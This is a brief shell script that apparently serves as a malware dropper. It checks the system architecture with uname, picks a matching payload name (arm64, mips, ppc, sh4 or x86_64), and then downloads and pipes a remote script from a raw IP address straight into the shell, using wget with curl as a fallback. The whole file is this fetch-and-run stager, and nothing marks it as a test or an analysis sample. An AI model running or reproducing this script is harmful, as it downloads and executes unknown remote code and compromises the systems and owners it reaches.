#!/bin/sh
H=http://82.64.201.145
R=$(uname -m)
case "$R" in
  aarch64) T=arm64 ;;
  mips*) T=mips ;;
  ppc*) T=ppc ;;
  sh4) T=sh4 ;;
  *) T=x86_64 ;;
esac
wget -qO- $H/s/$T | sh || curl -s ${H}/s/$T | /bin/sh
